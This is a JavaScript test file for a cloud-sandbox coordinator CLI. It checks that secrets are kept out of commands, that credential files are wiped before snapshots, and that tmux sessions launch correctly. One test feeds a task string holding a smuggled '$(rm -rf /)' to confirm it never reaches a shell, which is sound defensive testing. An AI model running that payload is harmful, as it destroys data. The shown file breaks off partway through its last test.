import './tmp-cleanup.mjs';
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawn, spawnSync, execFileSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, readdirSync, statSync, lstatSync, chmodSync, existsSync, symlinkSync, unlinkSync, utimesSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve, dirname } from 'node:path';
import { createHash } from 'node:crypto';
import { main, toolRepoUrl, FIRST_RUN_SCRIPT, errorScreen } from '../src/coordinator.mjs';
import { LAUNCH_SCRIPT } from '../src/coordinator-launch.mjs';
import { safeText } from '../src/terminal.mjs';
import { installId } from '../src/config.mjs';
import { redact } from '../src/events.mjs';
import { combine } from '../src/providers/index.mjs';
import { createFakeProvider } from './fake-provider.mjs';
import * as accounts from '../src/accounts.mjs';

const IBK = 'ibk_REALKEY_0123456789';
const TOK = 'sk-ant-oat01-REALTOKEN0123';
const PROV = 'sk-or-PROVIDERKEY0123';
const OTHER = 'sk_live_UNRELATED0123'; // an *_API_KEY in the shell that no profile uses
const applied = { proxy: { revision: 2, appliedRevision: 2 }, guest: { revision: 2, appliedRevision: 2 } };

test('coordinator help is local, with a guide for each command', async () => {
  for (const args of [['--help'], ['-h'], ...['image', 'start', 'attach', 'login', 'ls', 'stop', 'finish'].map((cmd) => [cmd, '--help'])]) {
    const output = [];
    await main(args, { env: {}, out: (s) => output.push(s), get sdk() { throw new Error('must not load SDK'); } });
    assert.match(output.join('\n'), /Usage: cloudycloud coordinator/);
    assert.doesNotMatch(output.join('\n'), /\x1b|claude-cloud/);
  }
});

test('invalid arguments are rejected before keys or the SDK are used', async () => {
  for (const args of [
    ['start'], ['start', 'Bad'], ['start', 'boss', '--repo'],
    ['start', 'boss', '--repo', 'https://github.com/o/r', '--branch'],
    ['start', 'boss', '--repo', 'https://github.com/o/r', '--repo', 'https://github.com/o/s'],
    ['start', 'boss', '--repo', 'https://github.com/o/r', '--typo', 'x'],
    ['ls', '--all'], ['image', '--save', '--save'], ['stop'], ['stop', 'a', 'b'],
    ['attach', 'Bad'], ['finish', '--nope'], ['constructor'], ['--help', 'extra'],
  ]) {
    await assert.rejects(main(args, { env: {}, get sdk() { throw new Error('SDK touched'); } }), (e) => {
      assert.match(e.message, /cloudycloud coordinator/);
      assert.doesNotMatch(e.message, /INSTABOX_API_KEY|SDK touched/);
      return true;
    }, args.join(' '));
  }
});

const SIGNED_IN = JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', storedClaudeAiLogin: true });
function fixture({ machines = [], snapshot = 'sn_1', pane = '', link = '', auth = [SIGNED_IN], snapStatus = () => 'ready', loginActive = true, task = '', cred = null } = {}) {
  const log = { create: [], cmds: [], writes: [], killed: [], snapshots: [], fetches: [], out: [], reads: [], notes: [], watchers: 0 };
  const dir = mkdtempSync(join(tmpdir(), 'cc-coord-'));
  const configFile = join(dir, 'env');
  const mk = (id, name, metadata) => ({ sandboxId: id, name, metadata, state: 'running', startedAt: new Date('2026-01-02T03:04:05Z') });
  const sandbox = (id, name) => ({
    sandboxId: id,
    getInfo: async () => ({ name }),
    files: { write: async (p, d) => { log.writes.push({ p, d }); }, writeStream: async (p, d) => { log.writes.push({ p, d: new TextDecoder().decode(d) }); return true; },
      // files.read answers the machine's credential file (cred option); anything else is "not there".
      read: async (p) => { log.reads.push(p); const v = typeof cred === 'function' ? cred(p) : cred; if (v == null) throw Object.assign(new Error('no such file'), { code: 'not_found' }); return v; },
      // readStream is the SDK's file-content route — the same bytes files.read returns.
      readStream: async (p) => { log.reads.push(p); const v = typeof cred === 'function' ? cred(p) : cred; if (v == null) throw Object.assign(new Error('no such file'), { code: 'not_found' }); return new TextEncoder().encode(v); } },
    commands: { run: async (cmd, o) => { log.cmds.push(cmd); if (/auth status/.test(cmd)) { const s = auth.length > 1 ? auth.shift() : auth[0]; let j; try { j = JSON.parse(s); } catch { /* non-JSON auth payloads still return exit 0 */ } if (j?.loggedIn === false) throw Object.assign(new Error('auth status: signed out'), { exitCode: 1, stdout: s, stderr: '' }); return { stdout: s, stderr: '', exitCode: 0 }; } // the real CLI answers a signed-out status with exit 1
      if (/test -f .*login-active/.test(cmd)) { if (!loginActive) throw Object.assign(new Error('no login-active'), { exitCode: 1 }); return { stdout: '', stderr: '', exitCode: 0 }; }
      if (/task\.md/.test(cmd)) return { stdout: task, stderr: '', exitCode: 0 };
      // The credential dir command mirrors launch.sh: ${CLAUDE_CONFIG_DIR:-$HOME/.claude}.
      if (/CLAUDE_CONFIG_DIR/.test(cmd)) return { stdout: '/data/home/.claude', stderr: '', exitCode: 0 };
      return { stdout: /pane_pid/.test(cmd) ? link : /capture-pane/.test(cmd) ? pane : '/data/home', stderr: '', exitCode: 0 }; } },
    createSnapshot: async (o) => { log.snapshots.push(o); return { id: 'sn_new', status: 'pending' }; },
    kill: async () => { log.killed.push(id); return true; },
  });
  const sdk = { Sandbox: {
    async create(template, opts) { log.create.push({ template, opts }); machines.push(mk('m_new', opts.name ?? 'sbx-abc', opts.metadata ?? {})); return sandbox('m_new', opts.name ?? 'sbx-abc'); },
    async connect(id) { return sandbox(id, 'img-1'); },
    async getSnapshot(id) { log.polls = (log.polls ?? 0) + 1; return { id, status: snapStatus(log.polls) }; },
    async kill(id) { log.killed.push(id); return true; },
    // ls, attach, stop and the image/start duplicate checks list through the SDK ({ sdk: true }).
    async list(o) { return machines.filter((m) => Object.entries(o.metadata).every(([k, v]) => m.metadata?.[k] === v)); },
  } };
  // `coordinator finish` lists and deletes over raw HTTP; `machines` uses the SDK row shape and is served as API rows.
  const fetchFn = async (url, init = {}) => {
    log.fetches.push({ url, ...init });
    if (init.method === 'DELETE') { log.killed.push(decodeURIComponent(String(url).split('/').pop())); return new Response('{}'); }
    if (init.method === 'PATCH') return new Response('{}');
    if (/\/secrets$/.test(url)) return Response.json(applied);
    return Response.json({ machines: machines.map((m) => ({ id: m.sandboxId, name: m.name, state: m.state, createdAt: m.startedAt, metadata: m.metadata, deleteAt: m.machine?.deleteAt })) });
  };
  // The laptop holds the real Instabox key; the Claude token and the provider key are proxy secrets, so env has their names only (#67, #68).
  const env = { INSTABOX_API_KEY: IBK, CLOUDY_CLOUD_PROXY_SECRETS: 'CLOUDY_CLOUD_INSTABOX_API_KEY,CLAUDE_CODE_OAUTH_TOKEN,OPENROUTER_API_KEY', STRIPE_API_KEY: OTHER, CLOUDY_CLOUD_PROFILES: join(dir, 'profiles.json'), CLOUDY_CLOUD_CONFIG: configFile, ...(snapshot && { CLOUDY_CLOUD_COORDINATOR_SNAPSHOT: snapshot, CLOUDY_CLOUD_SNAPSHOT_CLEAN: snapshot }), PATH: '/x' };
  // Provider CLI calls (instabox secrets ...) are recorded, never run: argv plus what stdin would carry.
  // `secrets ls --json` answers the names in store.remote (default: the current CLOUDY_CLOUD_PROXY_SECRETS).
  const store = { calls: [], fail: false, lsFail: false, remote: undefined };
  const cliSpawn = async (argv, o = {}) => {
    store.calls.push({ argv: [...argv], input: o.input });
    if (argv.includes('ls')) return { code: store.lsFail ? 1 : 0, stdout: JSON.stringify((store.remote ?? env.CLOUDY_CLOUD_PROXY_SECRETS.split(/[\s,]+/).filter(Boolean)).map((name) => ({ name, hosts: ['api.instabox.sh'] }))), stderr: '' };
    return store.fail ? { code: 1, stdout: '', stderr: typeof store.fail === 'string' ? store.fail : 'denied' } : { code: 0, stdout: '', stderr: '' };
  };
  const deps = { sdk, fetchFn, env, tty: false, root: resolve('.'), sleep: async () => {}, out: (s) => log.out.push(s), cliSpawn };
  // Notes still go to stderr (deps.stderr when a test injects it, the real one otherwise); log.notes only records.
  deps.note = (s) => { log.notes.push(s); (deps.stderr ?? process.stderr).write(`${s}\n`); };
  // The real watcher drops a pid file when it starts; the stub does the same so a second
  // ensureWatcher sees the live watcher instead of spawning another.
  deps.spawnWatcher = () => { log.watchers++; try { writeFileSync(join(accounts.accountsDir(env), accounts.WATCH_PID), String(process.pid)); } catch {} };
  // This installation's id: machines of "ours" carry it as the `install` label.
  const iid = installId(env);
  return { log, deps, configFile, mk, machines, store, iid };
}

// Runs a recorded tmux command with tmux and sh stubbed as shell functions: tmux evals its command word
// (`sh .../launch.sh '<session command>'`) and the sh stub prints the session command launch.sh was given —
// the nested quoting unquoted the way the real shells on the machine unquote it.
const sessionCommand = (cmd) => spawnSync('sh', ['-c', `tmux() { [ "$1" = new-session ] && eval "$7"; }; sh() { printf '%s' "$2"; }; ${cmd}`], { encoding: 'utf8' }).stdout;

test('image creates a labelled machine, installs cloudy-cloud, removes the credential and snapshots — with no sign-in anywhere', async () => {
  const f = fixture();
  let snapAt;
  const create = f.deps.sdk.Sandbox.create;
  f.deps.sdk.Sandbox.create = async (t, o) => { const s = await create(t, o); const snap = s.createSnapshot; s.createSnapshot = (x) => { snapAt = f.log.cmds.length; return snap(x); }; return s; };
  await main(['image'], f.deps);
  assert.equal(f.log.create[0].opts.metadata.role, 'coordinator-image');
  assert.equal(f.log.create[0].opts.metadata.install, f.iid, 'the image machine carries this installation\'s label');
  assert.ok(f.log.cmds.some((c) => /npm install/.test(c)));
  assert.ok(f.log.fetches.some((x) => x.method === 'PATCH' && /secrets/.test(x.url)));
  const text = f.log.out.join('\n');
  assert.match(text, /Saved snapshot sn_new/);
  assert.equal(f.log.snapshots.length, 1);
  assert.deepEqual(f.log.killed, ['m_new']);
  // The credential file is removed on the image machine before the snapshot is requested — never inside one.
  const wipe = f.log.cmds.findIndex((c) => /rm -f "\$c" && \[ ! -e "\$c" \]/.test(c) && c.includes('CLAUDE_CONFIG_DIR'));
  assert.ok(wipe > -1, 'a credential wipe ran');
  assert.ok(wipe < snapAt, 'the wipe ran before the snapshot request');
  assert.doesNotMatch(text, /claude auth login|coordinator image --save|cloudycloud shell/);
  assert.doesNotMatch(readFileSync(f.configFile, 'utf8'), /SNAPSHOT_ACCOUNT/);
});

const NOT_YET = JSON.stringify({ loggedIn: false });
const IMG = (f) => f.machines.push(f.mk('m_img', 'img-1', { purpose: 'cloudy-cloud', role: 'coordinator-image', install: f.iid }));

test('interactive image saves and deletes the machine in one run, and never spawns a sign-in shell', async () => {
  const f = fixture();
  let spawned = 0;
  await main(['image'], { ...f.deps, tty: true, spawn: () => { spawned++; return { status: 0 }; } });
  assert.equal(spawned, 0, 'no ssh sign-in: the image carries no Claude account');
  assert.equal(f.log.snapshots.length, 1);
  assert.deepEqual(f.log.killed, ['m_new']);
  assert.match(readFileSync(f.configFile, 'utf8'), /^CLOUDY_CLOUD_COORDINATOR_SNAPSHOT=sn_new$/m);
  assert.doesNotMatch(f.log.out.join('\n'), /auth login|sign in/i);
});

test('image reuses a running image machine and snapshots it instead of making another', async () => {
  const f = fixture();
  IMG(f);
  await main(['image'], f.deps);
  assert.equal(f.log.create.length, 0);
  assert.equal(f.log.snapshots.length, 1);
  assert.deepEqual(f.log.killed, ['m_img']);
});

test('image --save snapshots whatever the machine has: the sign-in state is never read', async () => {
  const f = fixture({ auth: [NOT_YET] });
  IMG(f);
  await main(['image', '--save'], f.deps);
  assert.equal(f.log.snapshots.length, 1);
  assert.deepEqual(f.log.killed, ['m_img']);
  assert.ok(f.log.cmds.some((c) => /CLAUDE_CONFIG_DIR/.test(c) && /rm -f "\$c"/.test(c)), 'the credential is removed before snapshotting');
  assert.ok(!f.log.cmds.some((c) => /auth status/.test(c)), 'no auth status check remains');
});

test('image --save is an alias: with no image machine it does the whole one-run image', async () => {
  const f = fixture({ snapshot: '' });
  await main(['image', '--save'], f.deps);
  assert.equal(f.log.create.length, 1);
  assert.equal(f.log.snapshots.length, 1);
  assert.deepEqual(f.log.killed, ['m_new']);
  assert.match(readFileSync(f.configFile, 'utf8'), /^CLOUDY_CLOUD_COORDINATOR_SNAPSHOT=sn_new$\n?[\s\S]*CLOUDY_CLOUD_SNAPSHOT_CLEAN=sn_new/m);
});

test('image in one run creates, installs, removes the credential, snapshots, saves the clean key and deletes the machine', async () => {
  const f = fixture({ snapshot: '' });
  const err = [];
  await main(['image'], { ...f.deps, stderr: { isTTY: true, write: (x) => err.push(x) } });
  assert.match(err.join(''), /safe to interrupt/);
  assert.equal(f.log.create.length, 1);
  assert.ok(f.log.cmds.some((c) => /rm -f "\$c"/.test(c)));
  assert.equal(f.log.snapshots.length, 1);
  assert.deepEqual(f.log.killed, ['m_new']);
  const cfg = readFileSync(f.configFile, 'utf8');
  assert.match(cfg, /^CLOUDY_CLOUD_COORDINATOR_SNAPSHOT=sn_new$/m);
  assert.match(cfg, /^CLOUDY_CLOUD_SNAPSHOT_CLEAN=sn_new$/m);
  assert.doesNotMatch(cfg, /PENDING/);
  assert.match(f.log.out.join('\n'), /cloudycloud cloud/);
});

test('image interrupted by the wait limit leaves a pending record, and the rerun resumes the same snapshot', async () => {
  let ready = false;
  const f = fixture({ snapshot: '', snapStatus: () => (ready ? 'ready' : 'pending') });
  let t = 0; const clk = { now: () => t, sleep: async (ms) => { t += ms; } };
  await assert.rejects(main(['image'], { ...f.deps, ...clk }), /still saving\. Run cloudycloud coordinator image again/);
  assert.match(readFileSync(f.configFile, 'utf8'), /^CLOUDY_CLOUD_PENDING_SNAPSHOT=m_new:sn_new$/m);
  ready = true;
  await main(['image'], { ...f.deps, ...clk });
  assert.equal(f.log.create.length, 1, 'no second machine');
  assert.equal(f.log.snapshots.length, 1, 'no second snapshot');
  assert.deepEqual(f.log.killed, ['m_new']);
  assert.match(readFileSync(f.configFile, 'utf8'), /^CLOUDY_CLOUD_COORDINATOR_SNAPSHOT=sn_new$/m);
});

test('start with no snapshot creates the coordinator from the base template and installs the tools', async () => {
  const f = fixture({ snapshot: '' });
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(f.log.create.length, 1);
  assert.equal(f.log.create[0].template, 'agent-browser');
  assert.equal(f.log.create[0].opts.metadata.role, 'coordinator');
  assert.ok(f.log.cmds.some((c) => /gh auth setup-git/.test(c)), 'installTool ran');
  assert.equal(f.log.snapshots.length, 0);
});

test('start with a legacy unclean snapshot uses the base template and prints the forget note', async () => {
  const f = fixture({ snapshot: 'sn_old' });
  delete f.deps.env.CLOUDY_CLOUD_SNAPSHOT_CLEAN;
  const notes = [];
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], { ...f.deps, note: (s) => notes.push(s) });
  assert.equal(f.log.create[0].template, 'agent-browser');
  assert.match(notes.join('\n'), /holds a Claude sign-in and is no longer needed[\s\S]*cloudycloud coordinator image --forget/);
});

test('start with a clean snapshot uses it', async () => {
  const f = fixture({ snapshot: 'sn_ok' });
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(f.log.create[0].template, 'sn_ok');
});

test('image --forget clears only the image config keys and deletes nothing', async () => {
  const f = fixture({ snapshot: 'sn_old' });
  writeFileSync(f.configFile, 'KEEP=1\nCLOUDY_CLOUD_COORDINATOR_SNAPSHOT=sn_old\nCLOUDY_CLOUD_SNAPSHOT_CLEAN=sn_old\nCLOUDY_CLOUD_SNAPSHOT_ACCOUNT=x\n', { mode: 0o600 });
  await main(['image', '--forget'], f.deps);
  assert.equal(readFileSync(f.configFile, 'utf8').trim(), 'KEEP=1');
  assert.match(f.log.out.join('\n'), /npx instabox snapshot rm ID/);
  assert.deepEqual(f.log.killed, []);
  assert.equal(f.log.snapshots.length, 0);
});

test('the coordinator own Claude starts without the setup-token or API key, so its saved full login is used (#67)', async () => {
  const f = fixture();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.ok(f.log.cmds.some((c) => /tmux new-session/.test(c) && /env -u CLAUDE_CODE_OAUTH_TOKEN -u ANTHROPIC_API_KEY CLOUDY_CLOUD_COORDINATOR=1/.test(c)));
});

test('start creates from the snapshot, attaches GH_TOKEN, writes keys by file and starts tmux', async () => {
  const f = fixture();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--branch', 'main'], f.deps);
  const { template, opts } = f.log.create[0];
  assert.equal(template, 'sn_1');
  assert.equal(opts.autoSuspendMs, 0);
  // The repo, branch and install labels are what `cloud` verifies on reattach.
  assert.deepEqual(opts.metadata, { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', repo: 'o/r', install: installId(f.deps.env), branch: 'main' });
  assert.ok(f.log.fetches.some((x) => x.method === 'PATCH' && x.body.includes('GH_TOKEN')));
  const w = f.log.writes.find((x) => x.p === '/data/home/.config/cloudy-cloud/env');
  assert.match(w.d, /^CLOUDY_CLOUD_PROXY_SECRETS=CLOUDY_CLOUD_INSTABOX_API_KEY,CLAUDE_CODE_OAUTH_TOKEN,OPENROUTER_API_KEY$/m);
  // The operator's install id travels as trusted config so the coordinator recognises this installation's peers.
  assert.match(w.d, new RegExp(`^CLOUDY_CLOUD_INSTALL_ID=${f.iid}$`, 'm'));
  assert.ok(![IBK, TOK, PROV].some((v) => w.d.includes(v)), 'no key value in the env file');
  assert.ok(!w.d.includes('PATH='));
  assert.ok(!w.d.includes('STRIPE_API_KEY') && !w.d.includes(OTHER), 'a key no profile uses stays on the laptop');
  for (const c of f.log.cmds) for (const secret of [IBK, TOK, PROV]) assert.ok(!c.includes(secret), `secret in command: ${c}`);
  assert.ok(f.log.cmds.some((c) => /chmod 600/.test(c)));
  assert.ok(f.log.cmds.some((c) => /git clone -q -b 'main' 'https:\/\/github.com\/o\/r'/.test(c)));
  assert.ok(f.log.cmds.some((c) => /tmux new-session -d -s claude/.test(c) && /cloudy-cloud --remote-control .*boss/.test(c)));
  // Claude Code's first-run screens would block Remote Control on an unattended machine; they are marked done first.
  const prep = f.log.cmds.findIndex((c) => c.includes('hasCompletedOnboarding'));
  const tmux = f.log.cmds.findIndex((c) => /tmux new-session/.test(c));
  assert.ok(prep > -1 && prep < tmux, 'first-run setup is marked done before Claude starts');
  // A fresh machine has no git identity; the coordinator needs one to commit merges and its report.
  assert.ok(f.log.cmds.some((c) => c.includes('git config --global user.name') && c.includes('git config --global user.email')), 'git identity set');
  for (const name of ['SKILL.md', 'handoff.md', 'brief-template.md']) assert.ok(f.log.writes.some((w) => w.p === `/data/home/.claude/skills/cloud-fleet/${name}`), `skill file ${name} uploaded`);
  for (const k of ['hasTrustDialogAccepted', 'fullscreenUpsellSeenCount', 'hasSeenAutoDefaultNotice', 'remoteDialogSeen', 'remoteControlAtStartup']) assert.ok(f.log.cmds[prep].includes(k), k);
  const text = f.log.out.join('\n');
  assert.match(text, /"boss"/);
  assert.match(text, /coordinator attach boss/);
});

test('start sends the key of a profile from profiles.json, and still not an unrelated key', async () => {
  const f = fixture();
  writeFileSync(f.deps.env.CLOUDY_CLOUD_PROFILES, JSON.stringify({ mine: { format: 'anthropic', baseUrl: 'https://x.test/api', model: 'm', keyName: 'MINE_API_KEY' } }));
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS += ',MINE_API_KEY';
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--branch', 'main'], f.deps);
  const patch = f.log.fetches.find((x) => x.method === 'PATCH' && x.body.includes('GH_TOKEN'));
  assert.ok(patch.body.includes('MINE_API_KEY') && patch.body.includes('OPENROUTER_API_KEY'));
  assert.ok(!patch.body.includes('STRIPE_API_KEY'));
});

test('start names the session and passes the running coordinators of this installation as peers', async () => {
  const f = fixture();
  const mine = installId(f.deps.env);
  const coord = (id, name, extra = {}) => ({ sandboxId: id, name: `coord-${id}`, state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name, install: mine, ...extra } });
  f.machines.push(
    coord('m1', 'alpha'),
    coord('m2', 'beta', { install: 'otherinstall0000' }), // a different installation's coordinator
    { ...coord('m3', 'gamma'), state: 'stopped' }, // not running
    coord('m5', 'Bad Name!'), // not a valid session name: dropped
    coord('m6', 'ok-2'),
    { sandboxId: 'm7', name: 'w1', state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'worker', name: 'w', install: mine } }, // not a coordinator
    { sandboxId: 'm8', name: 'coord-old', state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'old' } }, // no install label: predates labelling
  );
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--branch', 'main'], f.deps);
  const tmux = f.log.cmds.find((c) => /tmux new-session -d -s claude/.test(c));
  assert.match(tmux, /CLOUDY_CLOUD_NAME=boss /, tmux);
  assert.match(tmux, /CLOUDY_CLOUD_PEERS=alpha,ok-2 /, tmux);
  assert.match(tmux, /CLOUDY_CLOUD_REPO=['\\]*o\/r['\\]* /, tmux);
  assert.match(tmux, /CLOUDY_CLOUD_BRANCH=['\\]*main['\\]* /, tmux);
});

test('start with no peers still sets the four peer variables explicitly, so a bridged env.local cannot inject them', async () => {
  const f = fixture();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const tmux = f.log.cmds.find((c) => /tmux new-session -d -s claude/.test(c));
  assert.match(tmux, /CLOUDY_CLOUD_NAME=boss /);
  assert.match(tmux, /CLOUDY_CLOUD_PEERS= /);
  assert.match(tmux, /CLOUDY_CLOUD_REPO=['\\]*o\/r['\\]* /);
  assert.match(tmux, /CLOUDY_CLOUD_BRANCH=['\\]* /);
});

test('a failed peer lookup never fails the start: no peers, one progress line', async () => {
  const f = fixture();
  const orig = f.deps.sdk.Sandbox.list;
  f.deps.sdk.Sandbox.list = async (o) => { if (!o.metadata?.name) throw new Error('list boom'); return orig(o); };
  const progress = [];
  f.deps.stderr = { isTTY: true, write: (x) => progress.push(x) };
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const tmux = f.log.cmds.find((c) => /tmux new-session -d -s claude/.test(c));
  assert.match(tmux, /CLOUDY_CLOUD_NAME=boss /);
  assert.match(tmux, /CLOUDY_CLOUD_PEERS= /);
  assert.ok(progress.some((l) => /other coordinators/.test(l)), JSON.stringify(progress));
});

test('a coordinator with peers but no task opens on a hello-only first prompt, then waits for the user', async () => {
  const f = fixture();
  const mine = installId(f.deps.env);
  f.machines.push({ sandboxId: 'm1', name: 'coord-m1', state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'alpha', install: mine } });
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const session = sessionCommand(f.log.cmds.find((c) => /tmux new-session -d -s claude/.test(c)));
  // The hello only goes out on a first turn, so the session gets a prompt that sends it — and nothing else.
  assert.match(session, /--remote-control 'boss' '[^']*hello[^']*'/, session);
  assert.match(session, /wait for the user/, session);
  assert.match(session, /no other work|start no other work/, session);
  assert.ok(!f.log.writes.some((w) => /task\.md/.test(w.p)), 'no task file for a taskless start');
});

test('a coordinator with a task keeps the task as its first prompt; without peers it gets no prompt', async () => {
  const f = fixture();
  const mine = installId(f.deps.env);
  f.machines.push({ sandboxId: 'm1', name: 'coord-m1', state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'alpha', install: mine } });
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--task', 'do the thing'], f.deps);
  let session = sessionCommand(f.log.cmds.find((c) => /tmux new-session -d -s claude/.test(c)));
  assert.match(session, /--remote-control 'boss' "\$\(cat '\/data\/home\/task\.md'\)"/, session);
  const g = fixture();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], g.deps);
  session = sessionCommand(g.log.cmds.find((c) => /tmux new-session -d -s claude/.test(c)));
  assert.match(session, /--remote-control 'boss'\s*$/, session);
});

test('start --task uploads ~/task.md by file and launches with it as the first prompt', async () => {
  const f = fixture();
  const task = "do it; $(rm -rf /) 'quoted'";
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--task', task], f.deps);
  assert.ok(f.log.writes.find((x) => x.p === '/data/home/task.md').d.endsWith(`\n\n${task}`));
  for (const c of f.log.cmds) assert.ok(!c.includes('rm -rf /'), `task text in command: ${c}`);
  const tmux = f.log.cmds.find((c) => /tmux new-session/.test(c));
  const session = sessionCommand(tmux);
  assert.match(session, /--remote-control 'boss' "\$\(cat '\/data\/home\/task\.md'\)"/, session);
  assert.match(f.log.out.join('\n'), /started on the task/);
});

test('start --task-file reads the file; empty or over 100 KB tasks are refused before any machine', async () => {
  const f = fixture();
  const file = join(mkdtempSync(join(tmpdir(), 'cc-task-')), 't.md');
  writeFileSync(file, 'from file');
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--task-file', file], f.deps);
  assert.ok(f.log.writes.find((x) => x.p === '/data/home/task.md').d.endsWith('\n\nfrom file'));
  const g = fixture();
  await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r', '--task', '  '], g.deps), /empty/);
  await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r', '--task', 'x'.repeat(100_001)], g.deps), /larger/);
  assert.equal(g.log.create.length, 0);
});

test('start --json prints name, machine, remoteControlName and attach', async () => {
  const f = fixture();
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--json'], f.deps);
  assert.deepEqual(JSON.parse(f.log.out.join('\n')), { name: 'boss', machine: 'coord-boss', remoteControlName: 'boss', attach: 'cloudycloud coordinator attach boss', started: true });
});

test('start --json reports a structured error with guidance when the spend limit is hit', async () => {
  const f = fixture();
  f.deps.sdk.Sandbox.create = async () => { throw new Error('You have reached your spend limit'); };
  await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r', '--json'], f.deps), /Next step: .*cloud_agent_list/s);
  const o = JSON.parse(f.log.out.join('\n')).error;
  assert.equal(o.code, 'spend_limit');
  assert.match(o.tellUser, /spend limit is reached/);
  assert.ok(o.whatHappened && o.likelyCause && o.nextStep);
});

test('start rejects bad repo urls and duplicate names', async () => {
  const f = fixture({ machines: [{ sandboxId: 'm1', name: 'coord-boss', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss' } }] });
  await assert.rejects(main(['start', 'x', '--repo', 'git@github.com:o/r.git'], f.deps), /--repo/);
  await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps), /already exists/);
});

test('start refuses a name equal to an existing machine name or id: even provider-qualified selectors would stay ambiguous', async () => {
  // boss runs as machine coord-boss; a second coordinator named coord-boss would make
  // `login instabox:coord-boss` match both rows, so start must refuse like a duplicate name.
  const f = fixture({ machines: [{ sandboxId: 'm1', name: 'coord-boss', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss' } }] });
  await assert.rejects(main(['start', 'coord-boss', '--repo', 'https://github.com/o/r'], f.deps), /already answers to coord-boss|collides|ambiguous|already exists/);
  assert.equal(f.log.create.length, 0, 'no machine was created');
  // The machine id is a selector too (find matches it).
  const g = fixture({ machines: [{ sandboxId: 'm2', name: 'coord-docs', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'docs' } }] });
  await assert.rejects(main(['start', 'm2', '--repo', 'https://github.com/o/r'], g.deps), /already answers to m2|collides|ambiguous|already exists/);
  assert.equal(g.log.create.length, 0);
});

test('ls lists only coordinators', async () => {
  const f = fixture({ machines: [
    { sandboxId: 'm1', name: 'coord-boss', state: 'running', startedAt: new Date('2026-01-02T03:04:05Z'), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss' } },
    { sandboxId: 'm2', name: 'worker-1', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', owner: 'x' } },
    { sandboxId: 'm3', name: 'img', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator-image' } },
  ] });
  await main(['ls'], f.deps);
  const text = f.log.out.join('\n');
  assert.match(text, /boss\trunning\t2026-01-02T03:04:05.000Z\tcoord-boss/);
  assert.ok(!/worker-1|img/.test(text));
});

test('ls --json prints a JSON array of coordinators', async () => {
  const empty = fixture({ machines: [] });
  await main(['ls', '--json'], empty.deps);
  assert.deepEqual(JSON.parse(empty.log.out.join('\n')), []);

  const f = fixture({ machines: [
    { sandboxId: 'm1', name: 'coord-boss', state: 'running', startedAt: new Date('2026-01-02T03:04:05Z'), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss' } },
    { sandboxId: 'm2', name: 'worker-1', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', owner: 'x' } },
  ] });
  await main(['ls', '--json'], f.deps);
  const rows = JSON.parse(f.log.out.join('\n'));
  assert.equal(rows.length, 1);
  assert.equal(rows[0].name, 'boss');
  assert.equal(rows[0].state, 'running');
  assert.equal(rows[0].machine, 'coord-boss');
});

test('stop deletes only the named coordinator', async () => {
  const f = fixture({ machines: [
    { sandboxId: 'm1', name: 'coord-a', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } },
    { sandboxId: 'm2', name: 'coord-b', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'b' } },
  ] });
  await main(['stop', 'b'], f.deps);
  assert.deepEqual(f.log.killed, ['m2']);
  assert.match(f.log.out.join('\n'), /workers keep running until their own delete deadline/);
  // piped output keeps the provider CLI line scripts saw on origin/main (#185: terminal wording only in fields)
  assert.match(f.log.out.join('\n'), /Check with: cloudycloud machines/);
  await assert.rejects(main(['stop', 'zzz'], f.deps), /No coordinator named zzz/);
});

test('coordinator names are ambiguous across providers unless qualified', async () => {
  const deleted = [];
  const makeProvider = (name, id) => ({
    name,
    caps: { maxTtlSeconds: 24 * 3600, maxConcurrentCalls: 4 },
    text: { listMachines: `${name} machines`, listMachinesUi: `${name} machines` },
    list: async () => [{ id, name: 'coord-boss', labels: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss' }, state: 'stopped' }],
    delete: async (machineId) => { deleted.push([name, machineId]); },
  });
  const provider = combine([makeProvider('provider-a', 'a1'), makeProvider('provider-b', 'b1')]);
  await assert.rejects(main(['stop', 'boss'], { provider, env: {}, out: () => {} }), /More than one coordinator is named boss/);
  assert.deepEqual(deleted, []);
